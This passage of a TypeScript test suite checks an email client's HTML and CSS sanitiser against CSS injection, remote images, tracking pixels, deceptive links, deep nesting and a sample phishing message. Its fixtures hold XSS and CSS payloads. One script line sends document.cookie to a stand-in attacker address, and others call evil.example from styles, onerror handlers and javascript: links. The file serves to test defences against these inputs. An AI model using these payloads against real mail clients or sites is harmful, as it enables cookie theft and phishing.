    ['an import that appears when a namespace is removed', '@imp@namespace x;ort "https://evil.example/a.css";'],
    ['an import hidden by an HTML comment mark', '@imp-->ort "https://evil.example/a.css"; @imp<!--ort "https://evil.example/b.css";'],
    ['a remote picture', 'p{background:url(https://evil.example/a.png)}'],
    ['a remote picture in quotes', `p{background:url( "https://evil.example/a.png" )} a{background:URL('https://evil.example/b.png')}`],
    ['a remote picture that is never closed', 'p{background:url(https://evil.example/a.png'],
    ['a remote picture spelled with escapes', String.raw`p{background:\75\72\6c(https://evil.example/a.png)} a{background:u\r\l(https://evil.example/b.png)} b{background:\55 \52 \4c (https://evil.example/c.png)}`],
    ['a remote picture hidden by an HTML comment mark', 'p{background:u-->rl(https://evil.example/a.png)} a{background:ur<!--l(https://evil.example/b.png)}'],
    ['a remote picture in a set', 'p{background:image-set(url(https://evil.example/a.png) 1x, url(https://evil.example/b.png) 2x)} a{background:-webkit-image-set(url(https://evil.example/c.png) 1x)}'],
    ['a remote font', '@font-face{font-family:"x";src:url(https://evil.example/f.woff2) format("woff2")} p{font-family:x}'],
    ['a script address', 'p{background:url(javascript:alert(1))} a{background:url("vbscript:x")} b{x:javascript:alert(2)}'],
    ['an expression', 'p{width:expression(alert(1));height:EXPRESSION (alert(2));top:e\\78pression(alert(3))}'],
    ['a binding', 'p{behavior:url(x.htc);-moz-binding:url(https://evil.example/x.xml#x);-webkit-binding:url(y)}'],
    ['a binding after another declaration', 'p{color:red;behavior : url(x.htc)} a{color:blue; BEHAVIOR:url(y.htc)}'],
    ['a protocol-relative picture', 'p{background:url(//evil.example/a.png)}'],
    ['a file', 'p{background:url(file:///C:/Windows/win.ini)} a{background:url(\\\\evil.example\\share\\a.png)}'],
    ['a data address that is no picture', 'p{background:url(data:text/html;base64,PHNjcmlwdD4=)} a{background:url("data:image/svg+xml;base64,PHN2Zz4=")}'],
    ['a try to end the style element', 'p{color:red}</style><script>alert(1)</script><style>'],
  ];
  // A harmless property whose name merely ends like a dangerous one is left alone.
  includes(sanitizeCss('html{scroll-behavior:smooth} p{overscroll-behavior:contain}', none), 'scroll-behavior:smooth', 'scroll-behavior is no binding');
  for (const [what, css] of hostile) {
    for (const attribute of [false, true]) {
      const out = sanitizeCss(css, none, attribute);
      assertCss(out, `${what}${attribute ? ' (attribute)' : ''}`);
      excludes(out, /url\(/i, `${what}: no url() is left at all when nothing may be loaded`);
      if (attribute) excludes(out, /[{}]/, `${what}: an attribute holds declarations only`);
    }
  }
  // The same through the sanitiser: remote pictures in CSS are counted and blocked like any other.
  const sheet = clean('<style>p{background:url(https://pics.example/a.png)} a{background:u-->rl(https://pics.example/b.png)}</style><p style="background:url(https://pics.example/c.png);color:red">x</p><b style="background:u{}rl(https://pics.example/d.png)">y</b>');
  equal(sheet.remoteImages, 3, 'three remote pictures were found in the styles (the broken spelling is no picture)');
  equal(sheet.css, 'p{background:none} a{background:none}', 'the style sheet');
  equal(sheet.html, '<p style="background:none;color:red">x</p><b style="background:u  rl(https://pics.example/d.png)">y</b>', 'the attributes');
  const proxy = proxied();
  const allowed = sanitizeHtml('<style>p{background:url(https://pics.example/a.png)} td{background-image:url("cid:tile@x")}</style><p style="background:url(//pics.example/c.png)">x</p>', proxy.options);
  deepEqual(proxy.remote, ['https://pics.example/c.png', 'https://pics.example/a.png'], 'allowed pictures go through the proxy, with a complete address');
  deepEqual(proxy.cids, ['tile@x'], 'pictures of the message itself are looked up');
  equal(allowed.css, `p{background:url("${VIEW_SCHEME}://${TOKEN}/img/1")} td{background-image:url("${VIEW_SCHEME}://${TOKEN}/cid/0")}`, 'and are addressed inside the sandbox');
  equal(allowed.html, `<p style="background:url(&quot;${VIEW_SCHEME}://${TOKEN}/img/0&quot;)">x</p>`, 'in attributes too');
  // What mapUrl returns cannot break out of url("…").
  equal(sanitizeCss('p{background:url(cid:x)}', () => 'a")b\\c\nd(e)<f>'), 'p{background:url("abcdef")}', 'the mapped address is written without quotes, brackets and backslashes');
  // Harmless CSS passes untouched.
  const plain = 'p.note > a:hover, td[align="left"] { color: #ff0000 !important; margin: 0 auto; font: 12px/1.4 "Segoe UI", sans-serif } @media (max-width: 600px) { table { width: 100% } }';
  equal(sanitizeCss(plain, none), plain, 'ordinary CSS is not changed');
  equal(sanitizeCss('color:red;margin:0', none, true), 'color:red;margin:0', 'nor an ordinary style attribute');
});

test('the comment marks old programs put around a style sheet do not cost its first rule', () => {
  const outlook = '<html><head><style><!--\n /* Font Definitions */\n @font-face {font-family:Calibri; panose-1:2 15 5 2 2 2 4 3 2 4;}\n /* Style Definitions */\n p.MsoNormal, li.MsoNormal, div.MsoNormal {margin:0cm; font-size:11.0pt; font-family:"Calibri",sans-serif;}\n a:link {color:#0563C1;}\n--></style></head><body><p class="MsoNormal">Hello</p></body></html>';
  const result = clean(outlook);
  assertCss(result.css, 'a style sheet written by a word processor');
  assert(/^p\.MsoNormal, li\.MsoNormal, div\.MsoNormal \{margin:0cm;/.test(result.css.trim()), `the first rule starts the style sheet (${result.css.slice(0, 60)})`);
  includes(result.css, 'a:link {color:#0563C1;}', 'the following rules are there');
  excludes(result.css, /\\3c|--/, 'no remains of the comment marks');
});

/* ====================================================================== */
group('Sanitiser: pictures and trackers');
/* ====================================================================== */

test('remote pictures are replaced by a placeholder until they are allowed', () => {
  const html = '<p>Before</p><img src="https://pics.example/a.png" width="300" height="100" alt="A landscape"><img src="HTTP://PICS.example/b.png"><img src="//pics.example/c.png" alt="Relative"><p>After</p>';
  const calls: string[] = [];
  const blocked = clean(html, { remoteImage: (url) => (calls.push(url), null) });
  equal(blocked.remoteImages, 3, 'three remote pictures');
  equal(blocked.trackersBlocked, 0, 'none of them a tracker');
  deepEqual(calls, ['https://pics.example/a.png', 'http://pics.example/b.png', 'https://pics.example/c.png'], 'each is offered once, with its complete address');
  const seen = assertInert(blocked.html, blocked.css, 'blocked pictures');
  assert(!seen.tags.includes('img'), 'no picture element is written');
  equal(blocked.html, '<p>Before</p><span class="mf-blocked" style="width:300px" title="pics.example">A landscape</span><span class="mf-blocked" title="pics.example">Picture not loaded</span><span class="mf-blocked" title="pics.example">Relative</span><p>After</p>', 'placeholders name the host and show the description');
  const proxy = proxied();
  const allowed = sanitizeHtml(html, proxy.options);
  deepEqual(proxy.remote, calls, 'allowing them asks for the same addresses');
  equal(allowed.remoteImages, 3, 'and counts the same');
  equal(allowed.html, `<p>Before</p><img width="300" height="100" alt="A landscape" src="${VIEW_SCHEME}://${TOKEN}/img/0" loading="lazy"><img alt="" src="${VIEW_SCHEME}://${TOKEN}/img/1" loading="lazy"><img alt="Relative" src="${VIEW_SCHEME}://${TOKEN}/img/2" loading="lazy"><p>After</p>`, 'the pictures point at the proxy, never at the web');
  assertInert(allowed.html, allowed.css, 'allowed pictures');
  // A hostile description stays a description.
  const described = clean('<img src="https://pics.example/a.png" alt="&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;" width="99999">');
  assertInert(described.html, described.css, 'a hostile description');
  includes(described.html, 'style="width:1200px"', 'and a placeholder is never wider than a screen');
});

test('srcset is never used, except as a stand-in for a missing src', () => {
  const proxy = proxied();
  const result = sanitizeHtml('<img src="https://pics.example/main.png" srcset="https://evil.example/other.png 2x, https://evil.example/third.png 3x"><img srcset="https://pics.example/first.png 1x, https://evil.example/second.png 2x" alt="S"><img srcset="  ">', proxy.options);
  deepEqual(proxy.remote, ['https://pics.example/main.png', 'https://pics.example/first.png'], 'one address per picture');
  excludes(result.html, /srcset|evil\.example/, 'no srcset in the output');
  equal(result.remoteImages, 2, 'two pictures');
});

test('pictures of the message itself are mapped by their Content-ID', () => {
  const asked: string[] = [];
  const cidUrl = (cid: string): string | null => {
    asked.push(cid);
    return cid === 'logo@example.net' ? `${VIEW_SCHEME}://${TOKEN}/cid/0` : null;
  };
  const result = clean('<img src="cid:logo@example.net" alt="Logo" width="120"><img src="CID:missing@example.net" alt="Chart"><img src="cid:other"><table background="cid:logo@example.net"><tr><td style="background:url(cid:logo@example.net)">x</td></tr></table>', { cidUrl });
  deepEqual(asked, ['logo@example.net', 'missing@example.net', 'other', 'logo@example.net', 'logo@example.net'], 'every reference is looked up');
  includes(result.html, `<img width="120" alt="Logo" src="${VIEW_SCHEME}://${TOKEN}/cid/0">`, 'a picture that exists');
  includes(result.html, '<span class="mf-blocked">Chart</span>', 'a missing picture shows its description');
  includes(result.html, '<span class="mf-blocked">Picture missing</span>', 'or says that it is missing');
  includes(result.html, `<table background="${VIEW_SCHEME}://${TOKEN}/cid/0">`, 'as a background');
  includes(result.html, `style="background:url(&quot;${VIEW_SCHEME}://${TOKEN}/cid/0&quot;)"`, 'and in a style');
  equal(result.remoteImages, 0, 'these are not remote pictures');
  equal(result.trackersBlocked, 0, 'nor trackers');
  assertInert(result.html, result.css, 'inline pictures');
});

test('pictures embedded as data are kept when they are pictures', () => {
  const b64 = PNG.toString('base64');
  for (const type of ['png', 'jpeg', 'jpg', 'gif', 'webp', 'bmp', 'PNG']) {
    const result = clean(`<img src="data:image/${type};base64,${b64}" alt="e">`);
    equal(result.html, `<img alt="e" src="data:image/${type};base64,${b64}">`, `image/${type}`);
    equal(result.remoteImages + result.trackersBlocked, 0, 'embedded pictures are neither remote nor trackers');
  }
  equal(clean(`<img src="data:image/png;base64,${b64.slice(0, 20)}\n ${b64.slice(20)}">`).html, `<img alt="" src="data:image/png;base64,${b64}">`, 'line breaks inside the data are removed');
  for (const bad of [`data:image/svg+xml;base64,${b64}`, 'data:image/svg+xml,<svg onload=alert(1)>', `data:text/html;base64,${b64}`, `data:image/png,${b64}`, `data:image/png;base64,${b64}" onerror="alert(1)`, `data:image/png;charset=x;base64,${b64}`, `data:application/octet-stream;base64,${b64}`, 'data:image/png;base64,<script>']) {
    const result = clean(`<p>t</p><img src='${bad.replace(/'/g, '&#39;')}'>`);
    equal(result.html, '<p>t</p>', `${bad.slice(0, 40)} is dropped`);
  }
});

const TRACKER_ADDRESSES = [
  'https://acme.us1.list-manage.com/track/open.php?u=1&id=2',
  'https://u123.ct.sendgrid.net/wf/open?upn=abc',
  'https://mandrillapp.com/track/open.php?u=1',
  'https://email.mailgun.net/o/abc',
  'https://track.hubspotemail.net/e2t/o/abc',
  'https://t.news.example/e3t/Cto/abc',
  'https://abc.r.us-east-1.awstrack.me/I0/0100-abc',
  'https://go.sparkpostmail.com/q/abc',
  'https://mailtrack.io/trace/mail/abc.png',
  'https://www.google-analytics.com/collect?v=1',
  'https://ad.doubleclick.net/ddm/ad/x',
  'https://news.example/open.gif?u=1',
  'https://news.example/tracking.png',
  'https://news.example/pixel.gif',
  'https://news.example/beacon.png',
  'https://news.example/track/open/abc',
  'https://news.example/emailopen',
  'https://news.example/img.png?utm_source=mail',
  'https://news.example/img.png?a=1&tracking_id=5',
];

test('tracking pixels are dropped and never offered for loading', () => {
  const pixels: [string, string][] = [
    ['one by one', '<img src="https://t.example/p.png" width="1" height="1">'],
    ['zero width', '<img src="https://t.example/p.png" width="0" alt="">'],
    ['one pixel high', '<img src="https://t.example/p.png" height="1px" width="600">'],
    ['two by two', '<img src="https://t.example/p.png" width=2 height=2>'],
    ['not displayed', '<img src="https://t.example/p.png" style="display:none">'],
    ['not displayed, with spaces and capitals', '<img src="https://t.example/p.png" style="DISPLAY : NONE !important">'],
    ['hidden', '<img src="https://t.example/p.png" style="visibility:hidden">'],
    ['transparent', '<img src="https://t.example/p.png" style="opacity:0">'],
    ['sized by its style', '<img src="https://t.example/p.png" style="width:1px;height:1px">'],
    ['limited to nothing', '<img src="https://t.example/p.png" style="max-height:0">'],
    ...TRACKER_ADDRESSES.map((url): [string, string] => [`known address ${url}`, `<img src="${url.replace(/&/g, '&amp;')}" width="600" height="80" alt="banner">`]),
  ];
  for (const [what, html] of pixels) {
    const proxy = proxied();
    const result = sanitizeHtml(`<p>text</p>${html}`, proxy.options);
    equal(result.trackersBlocked, 1, `${what}: counted as a tracker`);
    equal(result.remoteImages, 0, `${what}: not counted as a remote picture`);
    deepEqual(proxy.remote, [], `${what}: never offered to the proxy, even with pictures allowed`);
    equal(result.html, '<p>text</p>', `${what}: nothing is left of it, not even a placeholder`);
  }
  // In styles and background attributes only the address can tell.
  for (const url of TRACKER_ADDRESSES) {
    const proxy = proxied();
    const result = sanitizeHtml(`<div style="background:url('${url}')">a</div><table background="${url.replace(/&/g, '&amp;')}"><tr><td>b</td></tr></table><style>p{background:url(${url})}</style>`, proxy.options);
    equal(result.trackersBlocked, 3, `${url} in styles and backgrounds`);
    equal(result.remoteImages, 0, 'not a remote picture');
    deepEqual(proxy.remote, [], 'never offered to the proxy');
    excludes(`${result.html}${result.css}`, /url\(|background=/, 'nothing points at it');
  }
  // Ordinary pictures are not mistaken for trackers.
  for (const html of ['<img src="https://pics.example/banner.png" width="600" height="20">', '<img src="https://pics.example/opening-hours.png">', '<img src="https://pics.example/tracks/album-cover.png" width="3" height="3">', '<img src="https://pics.example/a.png" style="opacity:0.5;width:120px">', '<img src="https://pics.example/open/door.jpg" width="10">', '<img src="https://cdn.example/e/o/photo.png" width="400">', '<img src="https://cdn.example/t/o/logo.png" width="90">']) {
    const result = clean(html);
    equal(result.trackersBlocked, 0, `${html} is no tracker`);
    equal(result.remoteImages, 1, 'but a remote picture');
  }
  equal(looksLikeTracker('https://pics.example/a.png', '1', undefined, ''), true, 'a width of one pixel is enough');
  equal(looksLikeTracker('https://pics.example/a.png', '100', '100', 'border:0'), false, 'a normal picture');
  // With the protection switched off, pixels are ordinary remote pictures: blocked until allowed, then loaded.
  const off = proxied({ blockTrackers: false });
  const unprotected = sanitizeHtml('<img src="https://t.example/p.png" width="1" height="1"><img src="https://news.example/open.gif?u=1">', off.options);
  deepEqual([unprotected.trackersBlocked, unprotected.remoteImages, off.remote.length], [0, 2, 2], 'without tracker blocking they count as remote pictures');
});

/* ====================================================================== */
group('Sanitiser: links, quotes, plain text and the editor');
/* ====================================================================== */

test('links lead to the web or to a mailbox, and nowhere else', () => {
  for (const address of SCRIPT_ADDRESSES) {
    const result = clean(`<a href="${address}" title="t">label</a>`);
    equal(result.html, '<a title="t">label</a>', `${address.slice(0, 40)}: the link loses its target`);
    deepEqual(result.links, [], 'and is not listed');
  }
  const good: [string, string][] = [
    ['https://example.org/path?a=1&amp;b=2#frag', 'https://example.org/path?a=1&b=2#frag'],
    ['HTTP://EXAMPLE.ORG', 'http://example.org/'],
    ['  https://example.org/with space  ', 'https://example.org/with%20space'],
    ['//example.org/protocol-relative', 'https://example.org/protocol-relative'],
    ['https://user:secret@example.org/private', 'https://example.org/private'],
    ['https://bank.example@evil.example/login', 'https://evil.example/login'],
    ['https://example.org:8443/x', 'https://example.org:8443/x'],
    ['https://xn--mnchen-3ya.example/', 'https://xn--mnchen-3ya.example/'],
    ['https://münchen.example/straße', 'https://xn--mnchen-3ya.example/stra%C3%9Fe'],
    ['mailto:someone@example.org?subject=Hello%20there', 'mailto:someone@example.org?subject=Hello%20there'],
    ['MAILTO:someone@example.org', 'MAILTO:someone@example.org'],
    ['https://example.org/\tta\nb', 'https://example.org/tab'],
    ['http:///example.org//x', 'http://example.org//x'],
    ['\n\t https://example.org/page \r\n', 'https://example.org/page'],
    ['https://example.org/page\u0001 ', 'https://example.org/page'],
  ];
  for (const [href, expected] of good) {
    const result = clean(`<a href="${href}">label</a>`);
    equal(result.html, `<a href="${expected.replace(/&/g, '&amp;')}" rel="noopener noreferrer nofollow">label</a>`, href);
    deepEqual(result.links, [{ url: expected, text: 'label', mismatch: false }], 'and is listed with its real target');
  }
  equal(safeLink('mailto:' + 'x'.repeat(2100)), null, 'a mail link of absurd length is refused');
  equal(safeLink(''), null, 'an empty address');
  equal(safeLink('   \n\t '), null, 'a blank address');
  // Places inside the message.
  equal(clean('<a href="#section-2">jump</a><a name="section-2">target</a><a href="#"></a><a href="#bad anchor">x</a><a name="bad name">y</a>').html, '<a href="#section-2" rel="noopener noreferrer nofollow">jump</a><a name="section-2">target</a><a></a><a>x</a><a>y</a>', 'anchors inside the message work, with tame names only');
  equal(clean('<a href="#section-2">jump</a>').links.length, 0, 'and are not listed as links');
  // Many links: the list has an end.
  equal(clean('<a href="https://example.org/x">l</a>'.repeat(2500)).links.length, 2000, 'at most 2000 links are listed');
});

test('a link whose text names another website is marked', () => {
  const cases: [string, string, boolean][] = [
    ['www.paypal.com', 'https://evil.example/', true],
    ['https://www.hansabank.example/secure/login', 'http://203.0.113.7/login.php?session=7f2c', true],
    ['paypal.com', 'https://www.paypal.com/signin', false],
    ['PayPal.com', 'https://paypal.com/', false],
    ['https://mail.example.co.uk/inbox', 'https://example.co.uk/', false],
    ['evil.co.uk', 'https://example.co.uk/', true],
    ['example.org', 'https://example.org.evil.example/', true],
    ['paypal.com', 'https://xn--pypal-4ve.com/', true],
    ['http://example.org:8080/path', 'https://example.org/', false],
    ['Click here', 'https://evil.example/', false],
    ['Read more at our site', 'https://evil.example/', false],
    ['', 'https://evil.example/', false],
    ['example.org', 'mailto:someone@example.org', true],
    ['someone@example.org', 'mailto:someone@example.org', false],
  ];
  for (const [text, url, expected] of cases) {
    equal(isLinkMismatch(text, url), expected, `"${text}" → ${url}`);
    const result = clean(`<a href="${url}"><b>${text}</b></a>`);
    equal(result.links[0]?.mismatch, expected, 'the same through the sanitiser');
    equal(result.links[0]?.text, text, 'with the visible text');
  }
  equal(clean('<a href="https://bank.example@evil.example/login">bank.example</a>').links[0].mismatch, true, 'a name in front of an @ does not count as the website');
});

test('quoted text is folded once there is something above it', () => {
  const fold = (html: string, collapseQuotes = true): string => clean(html, { collapseQuotes }).html;
  equal(fold('<p>Reply</p><blockquote>old <blockquote>older</blockquote></blockquote>'), '<p>Reply</p><details class="mf-quote"><summary>Quoted text</summary><blockquote>old <blockquote>older</blockquote></blockquote></details>', 'the outer quote is folded, the inner one is not folded again');
  for (const cls of ['gmail_quote', 'yahoo_quoted', 'protonmail_quote', 'x gmail_quote y']) includes(fold(`<p>Reply</p><div class="${cls}">old</div>`), `<details class="mf-quote"><summary>Quoted text</summary><div class="${cls}">old</div></details>`, `div.${cls}`);
  equal(fold('<blockquote>only a quote</blockquote><p>after</p>'), '<blockquote>only a quote</blockquote><p>after</p>', 'a message that starts with a quote shows it');
  equal(fold('<div> \n </div><br><hr><blockquote>q</blockquote>'), '<div> \n </div><br><hr><blockquote>q</blockquote>', 'white space, line breaks and rules are not "something above"');
  equal(fold('<img src="cid:x" alt="pic"><blockquote>q</blockquote>'), '<span class="mf-blocked">pic</span><details class="mf-quote"><summary>Quoted text</summary><blockquote>q</blockquote></details>', 'a picture is');
  equal(fold('<p>Reply</p><blockquote>one</blockquote><p>between</p><blockquote>two</blockquote>'), '<p>Reply</p><details class="mf-quote"><summary>Quoted text</summary><blockquote>one</blockquote></details><p>between</p><details class="mf-quote"><summary>Quoted text</summary><blockquote>two</blockquote></details>', 'every top-level quote gets its own fold');
  equal(fold('<p>Reply</p><blockquote>old</blockquote>', false), '<p>Reply</p><blockquote>old</blockquote>', 'folding can be switched off');
  equal(fold('<p>Reply</p><div class="not_a_gmail_quote_">x</div>'), '<p>Reply</p><div class="not_a_gmail_quote_">x</div>', 'similar class names are not quotes');
  equal(clean('<p>Reply</p><blockquote>old</blockquote>', { collapseQuotes: true, compose: true }).html, '<p>Reply</p><blockquote>old</blockquote>', 'nothing is folded in the editor');
});

test('plain text becomes HTML without becoming markup', () => {
  const hostile = 'Hi <b>there</b> & "you" \'all\'\n<script>alert(1)</script><img src=x onerror=alert(2)>\n</div></body><iframe src="https://evil.example/">\n&lt;already escaped&gt; &amp; &#x3C;';
  const out = textToHtml(hostile, true);
  const seen = assertInert(out.html, '', 'hostile plain text');
  deepEqual([...new Set(seen.tags)].sort(), ['a', 'body', 'div', 'head', 'html'], 'the text is one block with one link, and nothing else');
  equal(seen.text, `${hostile}\n`, 'and reads exactly as it was written');
  deepEqual(out.links, [{ url: 'https://evil.example/', text: 'https://evil.example/', mismatch: false }], 'an address in it is a link like any other');

  const linked = textToHtml('See https://example.org/a?b=1&c=2. Or (https://example.org/wiki/Mail_(software)), <https://example.org/x>, "https://example.org/q" and mail help@example.org! Not: javascript:alert(1) file:///c:/x ftp://example.org/y www.example.org', false);
  deepEqual(
    linked.links.map((l) => l.url),
    ['https://example.org/a?b=1&c=2', 'https://example.org/wiki/Mail_(software)', 'https://example.org/x', 'https://example.org/q', 'mailto:help@example.org'],
    'web and mail addresses become links, without the punctuation around them',
  );
  const linkedSeen = assertInert(linked.html, '', 'linked plain text');
  equal(linkedSeen.attributes.filter((a) => a.name === 'href').length, 5, 'five links, nothing else is clickable');
  includes(linked.html, '<a href="https://example.org/a?b=1&amp;c=2" rel="noopener noreferrer nofollow">https://example.org/a?b=1&amp;c=2</a>.', 'a link shows what it leads to');
  assert(linked.links.every((l) => !l.mismatch), 'so none of them can lie');

  const quoted = textToHtml('Answer\r\n\r\n> first level\r\n> > second level\r\n>> still second\r\n> back to first\r\nmy text\r\n> another quote', true);
  equal(
    quoted.html,
    '<div class="mf-plain">Answer\n\n<details class="mf-quote"><summary>Quoted text</summary><blockquote>first level\n<blockquote>second level\nstill second\n</blockquote>back to first\n</blockquote></details>my text\n<details class="mf-quote"><summary>Quoted text</summary><blockquote>another quote\n</blockquote></details></div>',
    'quote marks become nested quotes; every quote below the answer is folded',
  );
  excludes(textToHtml('Answer\n> quote', false).html, 'details', 'folding can be switched off');
  equal(textToHtml('> starts with a quote\nthen text', true).html, '<div class="mf-plain"><blockquote>starts with a quote\n</blockquote>then text\n</div>', 'a quote at the very top is not folded');
  equal(textToHtml('', true).html, '<div class="mf-plain">\n</div>', 'an empty text');
});

test('HTML that goes into the editor is stripped to formatting', () => {
  const quoted = clean('<style>p{color:red} body{background:url(https://pics.example/bg.png)}</style><p class="c" id="i" role="button" style="color:red;position:fixed;top:0;z-index:9999;background:url(https://pics.example/x.png);font-size:12px;width:expression(alert(1));display:none;margin:0 !important">text</p><img src="https://pics.example/a.png" width="1" height="1" alt="p"><script>x</script>', { compose: true });
  equal(quoted.html, '<p style="color: red; font-size: 12px">text</p><img width="1" height="1" alt="p" src="https://pics.example/a.png">', 'classes, ids, positions and style sheets go; safe inline styles stay');
  equal(quoted.css, '', 'no style sheet');
  deepEqual([quoted.remoteImages, quoted.trackersBlocked, quoted.removed.scripts], [1, 0, 1], 'pictures keep their address (the editor never loads them) and are counted');
  // Signatures and text snippets.
  equal(sanitizeFragment(''), '', 'nothing stays nothing');
  equal(sanitizeFragment('<p onclick="x()">Kind regards<br><b>Anna</b></p><script>alert(1)</script><img src="x" onerror="alert(2)"><a href="javascript:alert(3)">site</a><a href="https://example.org/" target="_blank">home</a>'), '<p>Kind regards<br><b>Anna</b></p><a>site</a><a href="https://example.org/" rel="noopener noreferrer nofollow">home</a>', 'a signature');
  // The draft itself: pictures that belong to it keep their address, whatever else claims to.
  const own = `${VIEW_SCHEME}://draft/d1/a1`;
  const kept: string[] = [];
  const draft = sanitizeComposeHtml(`<p>a<img src="${own}" alt="mine" onerror="alert(1)"><img src="cid:mf-keep-0" alt="forged"><img src="cid:mf-keep-7"><img src="${VIEW_SCHEME}://draft/other/zz"><img src=x "onerror=alert(2)"></p><script>alert(3)</script>`, (src) => {
    kept.push(src);
    return src === own ? src : null;
  });
  includes(draft, `<img alt="mine" src="${own}">`, 'the picture of the draft is kept');
  excludes(draft, /onerror|<script|draft\/other|mf-keep-7/, 'handlers, scripts and pictures of other drafts are not');
  deepEqual(kept.filter((src) => src === own).length, 1, 'the draft is asked about its own picture');
  assertInert(draft.replace(new RegExp(`${VIEW_SCHEME}://draft/d1/a1`, 'g'), `${VIEW_SCHEME}://${TOKEN}/att/0`), '', 'editor content', { compose: true });
  equal(sanitizeComposeHtml('', () => null), '', 'an empty draft');
  // Nesting that would exhaust the stack is cut, not fatal.
  const deep = sanitizeComposeHtml(`${'<div>'.repeat(5000)}deep${'</div>'.repeat(5000)}<p>shallow</p>`, () => null);
  includes(deep, '<p>shallow</p>', 'a draft with absurd nesting is still handled');
});

test('nesting beyond any real message is cut instead of taking the program down', () => {
  for (const depth of [300, 2000, 20000]) {
    const result = clean(`<p>before</p>${'<div>'.repeat(depth)}<b>deep</b><script>alert(1)</script>${'</div>'.repeat(depth)}<p>after</p>`);
    includes(result.html, '<p>before</p>', `${depth} levels: what comes before is there`);
    includes(result.html, '<p>after</p>', `${depth} levels: what comes after is there`);
    excludes(result.html, '<script', 'no script');
    const levels = (result.html.match(/<div>/g) ?? []).length;
    assert(levels > 100 && levels <= 300, `the nesting is cut at a fixed depth (${levels})`);
    equal((result.html.match(/<div>/g) ?? []).length, (result.html.match(/<\/div>/g) ?? []).length, 'and every element is closed again');
  }
  const link = clean(`<a href="https://example.org/">${'<span>'.repeat(5000)}label${'</span>'.repeat(5000)}</a>`);
  equal(link.links[0]?.url, 'https://example.org/', 'a link with absurd nesting inside is still found');
  // Sixty nested tables – more than any newsletter – are untouched.
  const tables = `${'<table><tbody><tr><td>'.repeat(60)}cell${'</td></tr></tbody></table>'.repeat(60)}`;
  equal(clean(tables).html, tables, 'deep but real nesting is kept completely');
  // A very long message is cut, not refused.
  const long = clean(`<p>start</p>${'<p>paragraph</p>'.repeat(400000)}`);
  includes(long.html.slice(0, 20), '<p>start</p>', 'a message of several megabytes is still shown');
});

/* ====================================================================== */
group('Sanitiser: a phishing message and a newsletter');
/* ====================================================================== */

/** The kind of message the demo mailbox holds: everything hostile at once, pointed at `probe`. */
function phishingHtml(probe: string): string {
  return `<!DOCTYPE html><html><head><meta charset="utf-8"></head><body style="margin:0;font-family:Arial,sans-serif">
<div style="max-width:560px;margin:0 auto;padding:24px">
<h2 style="color:#b42318">Your access to online banking will be suspended</h2>
<p>Dear customer,</p>
<p>we noticed an unusual sign-in. Confirm your details within <b>24 hours</b> to keep your access.</p>
<p><a href="${probe}/login.php?session=7f2c&amp;next=verify">https://www.hansabank.example/secure/login</a></p>
<form action="${probe}/collect" method="post"><input name="iban" placeholder="IBAN"><input name="pin" type="password" placeholder="PIN"><button>Confirm</button></form>
<script>document.title = 'pwned'; new Image().src = '${probe}/script-ran?c=' + encodeURIComponent(document.cookie); top.location = '${probe}/redirect';</script>
<img src="x" onerror="fetch('${probe}/onerror')">
<iframe src="${probe}/frame" width="1" height="1"></iframe>
<object data="${probe}/object"></object>
<embed src="${probe}/embed">
<link rel="stylesheet" href="${probe}/style.css">
<style>@import url('${probe}/import.css'); body { background: url('${probe}/background.png'); } @font-face { font-family: x; src: url('${probe}/font.woff2'); }</style>
<meta http-equiv="refresh" content="0;url=${probe}/refresh">
<base href="${probe}/base/">
<svg width="1" height="1"><script>fetch('${probe}/svg-script')</script><image href="${probe}/svg-image.png" /></svg>
<video src="${probe}/video.mp4" poster="${probe}/poster.png" autoplay></video>
<a href="javascript:fetch('${probe}/js-link')">Open the secure form</a>
<img src="${probe}/open.gif?u=8f3a91c2" width="1" height="1" alt="">
<p style="color:#7b8794;font-size:12px">Hansabank AG · This message was generated automatically.</p>
</div></body></html>`;
}

/** A newsletter: three real pictures, a link with tracking parameters and two tracking pixels. */
function newsletterHtml(base: string): string {
  return `<!DOCTYPE html><html><head><meta charset="utf-8"><style>.btn { background: #0f5c4d; color: #ffffff }</style></head><body style="margin:0">
<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#eef2f1"><tr><td align="center" style="padding:24px 12px">
<table role="presentation" width="600" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:12px;overflow:hidden">
<tr><td style="background:#0f5c4d;padding:22px 28px;color:#ffffff;font-size:22px;font-weight:700">Northwind Outdoors</td></tr>
<tr><td><img src="${base}/hero-autumn.jpg" width="600" height="260" alt="Autumn collection" style="display:block;width:100%;height:auto"></td></tr>
<tr><td style="padding:26px 28px"><h1 style="margin:0 0 10px;font-size:24px">The autumn trails are calling</h1>
<p><a class="btn" href="https://shop.northwind-outdoors.example/autumn?utm_source=newsletter&amp;utm_medium=email&amp;mc_eid=8f3a91c2">See the collection</a></p>
<table role="presentation" width="100%"><tr>
<td width="50%"><img src="${base}/pack-fjell38.jpg" width="264" height="180" alt="Fjell 38 backpack"></td>
<td width="50%"><img src="${base}/merino-crew.jpg" width="264" height="180" alt="Merino crew"></td>
</tr></table></td></tr>
<tr><td style="font-size:12px">You receive this because you joined the club. <a href="https://news.northwind-outdoors.example/unsubscribe?u=8f3a91c2">Unsubscribe</a></td></tr>
</table></td></tr></table>
<img src="${base}/open.gif?u=8f3a91c2&amp;c=autumn26" width="1" height="1" alt="" style="display:none">
<img src="${base}/metrics/pixel.png" width="1" height="1" alt="">
</body></html>`;
}

test('a phishing message is reduced to its text and one marked link', () => {
  const probe = 'http://203.0.113.7';
  for (const mode of ['blocked', 'allowed'] as const) {
    const proxy = proxied();
    const result = sanitizeHtml(phishingHtml(probe), mode === 'blocked' ? BLOCKED : proxy.options);
    const seen = assertInert(result.html, result.css, `phishing [pictures ${mode}]`);
    assertRaw(result.html, `phishing [pictures ${mode}]`);
    deepEqual(result.removed, { scripts: 1, forms: 4, embeds: 5, styles: 1 }, 'one script, a form with three controls, five embedded things, one style sheet');
    deepEqual(result.links, [{ url: `${probe}/login.php?session=7f2c&next=verify`, text: 'https://www.hansabank.example/secure/login', mismatch: true }], 'the one real link is listed and marked as lying');
    equal(result.trackersBlocked, 1, 'the pixel is blocked');
    equal(result.remoteImages, 1, 'the background of the style sheet is the only remote picture');
    // The address of the attacker appears exactly once: in the link the reader can see and inspect.
    const mentions = `${result.html}\n${result.css}`.split('203.0.113.7').length - 1;
    equal(mentions, 1, 'the address of the attacker is only in the visible link');
